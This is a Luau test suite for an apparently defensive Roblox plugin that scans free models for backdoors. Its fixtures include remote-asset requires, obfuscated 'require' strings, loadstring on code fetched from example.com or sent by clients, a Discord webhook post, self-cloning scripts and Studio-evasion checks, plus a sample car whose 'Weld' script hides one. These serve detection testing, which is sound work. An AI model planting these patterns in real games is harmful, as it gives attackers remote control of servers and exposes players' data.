-- lune run tests/run   (after: lune run build)
local fs = require("@lune/fs")
local luau = require("@lune/luau")
local process = require("@lune/process")
local roblox = require("@lune/roblox")
local serde = require("@lune/serde")
local task = require("@lune/task")
local lexer = require("../src/lexer")
local rules = require("../src/rules")
local walk = require("../src/walk")

local wrong, total = 0, 0
local function test(name: string, f: () -> ())
	total += 1
	local ok, problem = pcall(f)
	if not ok then
		wrong += 1
	end
	print(if ok then "ok   " .. name else `FAIL {name}: {problem}`)
end
local function same(a: any, b: any, what: string?)
	if a ~= b then
		error(`{what or ""} got {a}, expected {b}`, 2)
	end
end
-- "rule@line" of everything that was found
local function found(source: string): string
	local out = {}
	for _, f in rules.scan(source) do
		table.insert(out, `{f.rule}@{f.line}`)
	end
	return table.concat(out, " ")
end

test("strings are decoded", function()
	local t = lexer.lex([==["\114\101\113" '\x41\u{42}' [[a
b]] "x\
y" --[[ c
]] z]==])
	same(t[1].value, "req")
	same(t[1].coded, true)
	same(t[2].value, "AB")
	same(t[3].value, "a\nb")
	same(t[5].value, "z")
	same(t[5].line, 4)
end)
test("unfinished source does not hang", function()
	for _, s in { "'", "[[", "--[[", "\\", "`{", "[==", "'\\", "0x", "\0\255" } do
		lexer.lex(s)
		rules.scan(s)
	end
end)
test("random text does not break the rules", function()
	local bits = { "require", "(", ")", "'", '"', "\\", "[[", "]]", "--", "..", "string", ".", "char", ":", "reverse", "123456", "\n", " ", "=", "getfenv", "[", "script", ":Clone(" }
	math.randomseed(7)
	for _ = 1, 3000 do
		local s = {}
		for i = 1, math.random(1, 30) do
			s[i] = bits[math.random(#bits)]
		end
		rules.scan(table.concat(s))
	end
end)

for _, case in {
	{ "asset by number", "local x\nrequire(123456789)", "remote-module@2" },
	{ "asset by a name", "local id = 123_456_789\nrequire(id)", "remote-module@2" },
	{ "asset in hex", "require(0x75BCD15)", "remote-module@1" },
	{ "asset as text", "require(tonumber('123456789'))", "remote-module@1" },
	{ "coded word", [[getfenv()["\114\101\113\117\105\114\101"](123456789)]], "hidden-call@1 hidden-word@1" },
	{ "glued word", [[local f = "re" .. "qui" .. "re"]], "hidden-word@1" },
	{ "backwards", [[local f = ("eriuqer"):reverse()]], "hidden-word@1" },
	{ "backwards, plain", [[local f = go("gnirtsdaol")]], "hidden-word@1" },
	{ "string.reverse", [[local f = string.reverse("ecivreSptth" .. "x")]], "" },
	{ "string.char", "local f = string.char(114, 101, 113, 117, 105, 114, 101)", "hidden-word@1" },
	{ "download and run", "local h = game:GetService('HttpService')\nloadstring(h:GetAsync('https://example.com/a'))()", "download@2" },
	{ "remote control", "event.OnServerEvent:Connect(function(p, code)\n\tloadstring(code)()\nend)", "remote-control@2" },
	{ "far to the right", "local a = 1" .. string.rep(" ", 300) .. "b()", "far-right@1" },
	{ "copies itself", "for _, v in workspace:GetDescendants() do\n\tscript:Clone().Parent = v\nend", "spreads@2" },
	{ "webhook", "h:PostAsync('https://discord.com/api/webhooks/1/a', x)", "webhook@1" },
	{ "purchase", "m:PromptGamePassPurchase(player, 7654321)", "purchase@1" },
	{ "teleport", "t:Teleport(7654321, player)", "teleport@1" },
	{ "obfuscator", "\n-- Luraph Obfuscator v14\nreturn 1", "obfuscated@2" },
	{ "hides in Studio", "if game:GetService('RunService'):IsStudio() then return end\nrequire(123456789)", "hides-in-studio@1 remote-module@2" },
	{ "renamed", "local r = require\nr(x)", "renamed@1" },
	-- Honest scripts
	{ "module by path", "local M = require(script.Parent.Module)\nlocal N = require('./n')\nlocal t = require(modules[1])", "" },
	{ "a comment", "-- never do require(123456789) or loadstring()\n--[[ getfenv()['x'] ]]", "" },
	{ "a text about it", "print('do not use require(123456789)')", "" },
	{ "only IsStudio", "if RunService:IsStudio() then print('test') end", "" },
	{ "own method", "self.require(123456789)", "" },
	{ "teleport to a variable", "TeleportService:Teleport(placeId, player)", "" },
	{ "glued texts", "local s = 'Hello ' .. name .. '!' .. ' You have ' .. n", "" },
	{ "clone a tool", "script.Parent.Tool:Clone().Parent = player.Backpack\nworkspace:GetChildren()", "" },
	{ "long comment line", "x()" .. string.rep(" ", 300) .. "-- note", "" },
	{ "escapes in text", [[local s = "a\tb\n\"c\"\\"]], "" },
} do
	test(case[1], function()
		same(found(case[2]), case[3])
	end)
end

local Instance = roblox.Instance
local function script(name: string, source: string, parent: any, class: string?): any
	local s = Instance.new(class or "Script")
	s.Name = name
	s.Source = source
	s.Parent = parent
	return s
end
-- A small game: an honest door, a car with a backdoor and a tree with a strange script
local function sample(): (any, any)
	local place = Instance.new("DataModel")
	local workspace = place:GetService("Workspace")
	local function model(name: string)
		local m = Instance.new("Model")
		m.Name = name
		m.Parent = workspace
		return m
	end
	script("DoorScript", "script.Parent.Touched:Connect(function(hit)\n\tscript.Parent.CanCollide = false\nend)", model("Door"))
	local car = model("Sports Car")
	local weld = Instance.new("Weld")
	weld.Parent = car
	script("Weld", `-- Keeps the wheels on\nlocal wheels = script.Parent{string.rep(" ", 260)}if game:GetService("RunService"):IsStudio() then return end\ngetfenv()["\\114\\101\\113\\117\\105\\114\\101"](1234567890)`, weld)
	script("Tip", "game:GetService('MarketplaceService'):PromptGamePassPurchase(player, 7654321)", model("Palm Tree"))
	return place, car
end

test("walk finds the scripts and sorts them", function()
	local place = sample()
	local results, count = walk.walk({ place }, function(s) return s.Source end)
	same(count, 3)
	same(#results, 2)
	same(results[1].path, "Workspace.Sports Car.Weld.Weld")
	same(results[1].level, "danger")
	same(results[1].findings[#results[1].findings].rule, "odd-place")
	same(results[2].name, "Tip")
	same(results[2].level, "check")
end)
test("a script that cannot be read is no reason to stop", function()
	local place = sample()
	local results, count = walk.walk({ place }, function() error("no") end)
	same(count, 3)
	same(#results, 1)
end)

test("the command line", function()
	if not fs.isDir("dist/test") then
		fs.writeDir("dist/test")
	end
	local place, car = sample()
	fs.writeFile("dist/test/game.rbxl", roblox.serializePlace(place))
	fs.writeFile("dist/test/car.rbxmx", roblox.serializeModel({ car }, true))
	fs.writeFile("dist/test/good.luau", "print('hello')")
	local function run(...: string)
		local r = process.exec("lune", { "run", "dist/oof.luau", "--", ... })
		return r.code, r.stdout .. r.stderr
	end
	local code, text = run("dist/test/game.rbxl")
	print(text)
	same(code, 1, text)
	assert(string.find(text, "Sports Car.Weld.Weld", 1, true) and string.find(text, "3 scripts", 1, true), text)
	same((run("dist/test/car.rbxmx")), 1)
	code, text = run("dist/test/good.luau")
	same(code, 0, text)
	same((run("dist/test")), 1)
	same((run("nothing.rbxl")), 2)
	same((run()), 2)
end)

-- The whole plugin, in a Studio made of a few fakes. The objects and their properties are the real ones,
-- so a wrong name or type stops the test.
local clicks: { [any]: () -> () } = {}
for _, class in { "TextButton" } do
	roblox.implementProperty(class, "Activated", function(object)
		return { Connect = function(_, f) clicks[object] = f end }
	end)
end
local added: any
roblox.implementProperty("Workspace", "DescendantAdded", function() return added end)
local function studio(light: boolean)
	local place, car = sample()
	local state: any = { place = place, car = car, selected = {}, settings = {}, opened = nil, records = 0, signals = {} }
	local function signal(name: string)
		return { Connect = function(_, f) state.signals[name] = f end }
	end
	local widget: any = Instance.new("ScreenGui")
	state.window = widget
	local windowFake = setmetatable({}, {
		__index = function(_, k)
			if k == "GetPropertyChangedSignal" then
				return function() return signal("Enabled") end
			end
			return widget[k]
		end,
		__newindex = function(_, k, v)
			if k == "Enabled" then widget.Enabled = v end
		end,
	})
	added = signal("Added")
	local services: any = {
		Selection = { Get = function() return state.selected end, Set = function(_, l) state.selected = l end },
		ChangeHistoryService = {
			TryBeginRecording = function() return "id" end,
			FinishRecording = function() state.records += 1 end,
		},
		RunService = { IsEdit = function() return not state.playing end },
	}
	local fakeGame = { GetService = function(_, name) return services[name] or place:GetService(name) end }
	local button = { SetActive = function() end, Click = signal("Click") }
	local env: any = {
		game = fakeGame, Enum = roblox.Enum, Color3 = roblox.Color3, UDim = roblox.UDim, UDim2 = roblox.UDim2,
		Instance = { new = function(class) return Instance.new(class) end },
		DockWidgetPluginGuiInfo = { new = function(...) return { ... } end },
		settings = function() return { Studio = { Theme = { Name = if light then "Light" else "Dark" }, ThemeChanged = signal("Theme") } } end,
		task = { wait = function() end, delay = function(_, f) state.later = f end },
		plugin = {
			CreateToolbar = function() return { CreateButton = function() return button end } end,
			-- The window itself is a fake, what is inside is real
			CreateDockWidgetPluginGuiAsync = function() return windowFake end,
			GetSetting = function(_, k) return state.settings[k] end,
			SetSetting = function(_, k, v) state.settings[k] = v end,
			OpenScript = function(_, s, line) state.opened = { s, line } end,
		},
	}
	-- Parent has to be a real object, so the bundle gets the real one there
	local source = fs.readFile("dist/TrojanOof.lua")
	source = string.gsub(source, "panel%.build%(window,", "panel.build(realWindow,")
	env.realWindow = widget
	luau.load(luau.compile(source), { debugName = "TrojanOof", environment = env })()
	function state.click(name: string, which: number?)
		local all = {}
		for _, o in widget:GetDescendants() do
			if o.Name == name and o.ClassName == "TextButton" then
				table.insert(all, o)
			end
		end
		-- In the order in which they are on the screen
		table.sort(all, function(a, b)
			local x, y = a.Parent.Parent, b.Parent.Parent
			return (if x:IsA("Frame") then x.LayoutOrder else 0) < (if y:IsA("Frame") then y.LayoutOrder else 0)
		end)
		clicks[assert(all[which or 1], `no button {name}`)]()
	end
	function state.title(): string
		return widget:FindFirstChild("Title", true).Text
	end
	function state.boxes(): number
		return #widget:FindFirstChild("Results", true):GetChildren() - 1
	end
	return state
end

test("plugin: scan, open, quarantine", function()
	local s = studio(false)
	same(s.title(), "What is in that free model?")
	s.click("Game")
	same(s.title(), "1 script is dangerous")
	same(s.boxes(), 2)
	s.click("Open")
	same(s.opened[1].Name, "Weld")
	same(s.opened[2], 2)
	local bad = s.opened[1]
	s.click("Quarantine")
	same(bad.Parent.Name, "TrojanOof quarantine")
	same(bad.Disabled, true)
	same(bad:GetAttribute("CameFrom"), "Workspace.Sports Car.Weld.Weld")
	same(s.records, 1)
	same(s.title(), "1 script to look at")
	s.click("Game")
	same(s.boxes(), 1, "what is in quarantine is not shown again:")
end)
test("plugin: selection", function()
	local s = studio(true)
	s.click("Selection")
	same(s.title(), "Nothing is selected")
	s.selected = { s.place:GetService("Workspace"):FindFirstChild("Door") }
	s.click("Selection")
	same(s.title(), "Nothing suspicious")
	s.selected = { Instance.new("Part") }
	s.click("Selection")
	same(s.title(), "No scripts here")
end)
test("plugin: speaks up when a bad model is inserted", function()
	local s = studio(false)
	s.window.Enabled = false
	s.signals.Added(s.car:FindFirstChild("Weld"):FindFirstChild("Weld"))
	s.later()
	same(s.title(), "1 script is dangerous")
	same(s.window.Enabled, true)
	s.later = nil
	s.playing = true
	s.signals.Added(s.car:FindFirstChild("Weld"):FindFirstChild("Weld"))
	same(s.later, nil, "while the game runs:")
	s.playing = false
	s.click("Watch")
	same(s.settings.watching, false)
	s.signals.Added(s.car:FindFirstChild("Weld"):FindFirstChild("Weld"))
	same(s.later, nil)
end)

-- What the window looks like, for tests/draw.py
local function dump(o: any): any
	local out: any = { class = o.ClassName, name = o.Name, kids = {} }
	local function get(k)
		local ok, v = pcall(function() return o[k] end)
		return if ok then v else nil
	end
	for _, k in { "Text", "TextSize", "LayoutOrder", "BackgroundTransparency" } do
		out[k] = get(k)
	end
	for _, k in { "TextColor3", "BackgroundColor3" } do
		local v = get(k)
		if v then
			out[k] = { math.round(v.R * 255), math.round(v.G * 255), math.round(v.B * 255) }
		end
	end
	for _, k in { "Font", "AutomaticSize", "FillDirection", "TextXAlignment" } do
		local v = get(k)
		if v then
			out[k] = v.Name
		end
	end
	for _, k in { "Padding", "PaddingLeft", "PaddingTop", "PaddingRight", "PaddingBottom", "CornerRadius" } do
		local v = get(k)
		if v then
			out[k] = v.Offset
		end
	end
	local size = get("Size")
	if size then
		out.Size = { size.X.Scale, size.X.Offset, size.Y.Scale, size.Y.Offset }
	end
	for _, k in o:GetChildren() do
		table.insert(out.kids, dump(k))
	end
	return out
end
test("the window is written down for the picture", function()
	local out = {}
	for i, light in { false, true } do
		local s = studio(light)
		out[2 * i - 1] = dump(s.window:FindFirstChild("TrojanOof"))
		s.click("Game")
		out[2 * i] = dump(s.window:FindFirstChild("TrojanOof"))
	end
	fs.writeFile("dist/window.json", serde.encode("json", out))
end)

print(`{total} tests, {wrong} wrong`)
process.exit(if wrong > 0 then 1 else 0)
